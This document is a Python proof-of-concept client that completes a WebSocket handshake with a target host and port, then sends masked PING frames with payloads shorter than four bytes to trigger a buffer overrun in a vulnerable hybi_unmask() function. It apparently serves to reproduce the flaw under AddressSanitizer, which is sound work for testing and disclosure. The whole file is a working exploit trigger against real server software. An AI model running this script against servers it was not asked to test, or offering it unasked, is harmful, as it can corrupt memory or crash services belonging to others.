#!/usr/bin/env python3
# Usage: python3 websocket-mask-overflow-client.py HOST PORT
#
# Send masked WebSocket PING frames with payloads shorter than four bytes.
# In vulnerable versions, hybi_unmask() processes up to four bytes even when
# the payload is shorter, reading and writing beyond the corresponding buffers.
# Run the server with AddressSanitizer to observe the memory access reliably.

import base64
import hashlib
import os
import socket
import sys


def read_upgrade_response(sock: socket.socket, key: bytes) -> None:
    response = bytearray()
    while b"\r\n\r\n" not in response:
        data = sock.recv(4096)
        if not data:
            raise ConnectionError("server closed the connection during the WebSocket upgrade")
        response.extend(data)
        if len(response) > 65536:
            raise ValueError("WebSocket upgrade response headers are too large")

    headers = response.split(b"\r\n\r\n", 1)[0].split(b"\r\n")
    if not headers[0].startswith(b"HTTP/1.1 101 "):
        raise ConnectionError(f"WebSocket upgrade failed: {headers[0].decode('latin1')}")
    expected = base64.b64encode(hashlib.sha1(key + b"258EAFA5-E914-47DA-95CA-C5AB0DC85B11").digest())
    accept = next((line.split(b":", 1)[1].strip() for line in headers[1:] if line.lower().startswith(b"sec-websocket-accept:")), b"")
    if accept != expected:
        raise ConnectionError("WebSocket upgrade returned an invalid Sec-WebSocket-Accept header")


def main() -> int:
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} HOST PORT", file=sys.stderr)
        return 2

    host = sys.argv[1]
    port = int(sys.argv[2])
    key = base64.b64encode(os.urandom(16))
    request = b"\r\n".join((
        b"GET / HTTP/1.1",
        b"Host: " + host.encode("ascii") + b":" + str(port).encode("ascii"),
        b"Upgrade: websocket",
        b"Connection: Upgrade",
        b"Sec-WebSocket-Key: " + key,
        b"Sec-WebSocket-Version: 13",
        b"Sec-WebSocket-Protocol: binary",
        b"",
        b"",
    ))

    with socket.create_connection((host, port), timeout=10) as sock:
        sock.sendall(request)
        read_upgrade_response(sock, key)
        print("WebSocket upgrade succeeded", flush=True)

        mask = b"\x01\x02\x03\x04"
        for length in range(4):
            payload = bytes(range(length))
            masked = bytes(value ^ mask[index] for index, value in enumerate(payload))
            frame = bytes((0x89, 0x80 | length)) + mask + masked
            print(f"sending masked PING with {length}-byte payload", flush=True)
            sock.sendall(frame)
            # Each PING elicits a PONG, confirming that the frame was parsed.
            reply = sock.recv(4096)
            if not reply:
                raise ConnectionError(f"server closed after the {length}-byte PING")
            if reply[0] != 0x8A:
                raise ConnectionError(f"expected WebSocket PONG after the {length}-byte PING, got {reply[:8]!r}")
            print("received PONG", flush=True)

    print("All four frames were parsed. Inspect an ASan server log for the buffer overrun.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
